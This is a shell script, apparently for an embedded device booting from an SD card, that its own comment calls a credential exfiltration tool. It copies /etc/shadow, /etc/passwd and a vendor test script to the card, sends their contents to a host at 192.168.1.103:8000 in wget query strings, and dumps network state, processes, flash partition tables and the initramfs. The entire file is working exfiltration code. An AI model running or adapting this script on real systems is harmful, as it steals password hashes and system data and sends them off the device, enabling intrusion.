#!/bin/sh
# Exfiltrate credentials and system info

# Run wait_net as subprocess
/tmp/sdcard/test_shell/00_wait_net.sh
if [ $? -ne 0 ]; then
    exit 1
fi

. /tmp/sdcard/test_shell/common.sh

PC_IP="192.168.1.103"
PC_PORT="8000"

log "Starting exfiltration..."

# Copy to SD card as backup FIRST (more reliable)
log "Copying /etc/shadow to SD..."
cp /etc/shadow /tmp/sdcard/shadow.bak 2>/dev/null
sync
log "shadow.bak size: $(wc -c < /tmp/sdcard/shadow.bak 2>/dev/null || echo 0)"

log "Copying /etc/passwd to SD..."
cp /etc/passwd /tmp/sdcard/passwd.bak 2>/dev/null
sync
log "passwd.bak size: $(wc -c < /tmp/sdcard/passwd.bak 2>/dev/null || echo 0)"

log "Copying /etc/inittab to SD..."
cp /etc/inittab /tmp/sdcard/inittab.bak 2>/dev/null
sync

# Try HTTP exfiltration with simple GET
log "Exfiltrating via HTTP GET with file content..."
if [ -s /tmp/sdcard/shadow.bak ]; then
    wget -T 10 "http://${PC_IP}:${PC_PORT}/shadow?$(cat /tmp/sdcard/shadow.bak | tr '\n' ',' | sed 's/,/%2C/g')" -O /dev/null 2>&1
    log "wget shadow exit code: $?"
fi

if [ -s /tmp/sdcard/passwd.bak ]; then
    wget -T 10 "http://${PC_IP}:${PC_PORT}/passwd?$(cat /tmp/sdcard/passwd.bak | tr '\n' ',' | sed 's/,/%2C/g')" -O /dev/null 2>&1
    log "wget passwd exit code: $?"
fi

# Get check_test_shell script if it exists
if [ -f /usr/bin/check_test_shell.sh ]; then
    cp /usr/bin/check_test_shell.sh /tmp/sdcard/check_test_shell.sh.bak 2>/dev/null
    sync
    wget -T 10 "http://${PC_IP}:${PC_PORT}/check_test_shell.sh?$(cat /usr/bin/check_test_shell.sh | tr '\n' ',' | sed 's/,/%2C/g')" -O /dev/null 2>&1
    log "wget check_test_shell.sh exit code: $?"
fi

# Dump network info to files
ifconfig > /tmp/sdcard/ifconfig.txt 2>&1
netstat -tuln > /tmp/sdcard/netstat.txt 2>&1
ps > /tmp/sdcard/ps.txt 2>&1
cat /proc/cmdline > /tmp/sdcard/cmdline.txt 2>&1
cat /proc/mtd > /tmp/sdcard/mtd.txt 2>&1
sync

# Dump initramfs (if /dev/ram0 exists)
if [ -b /dev/ram0 ]; then
    dd if=/dev/ram0 of=/tmp/sdcard/initramfs_dump.bin bs=1M count=10 2>/dev/null &
fi

log "Exfiltration complete"
exit 0
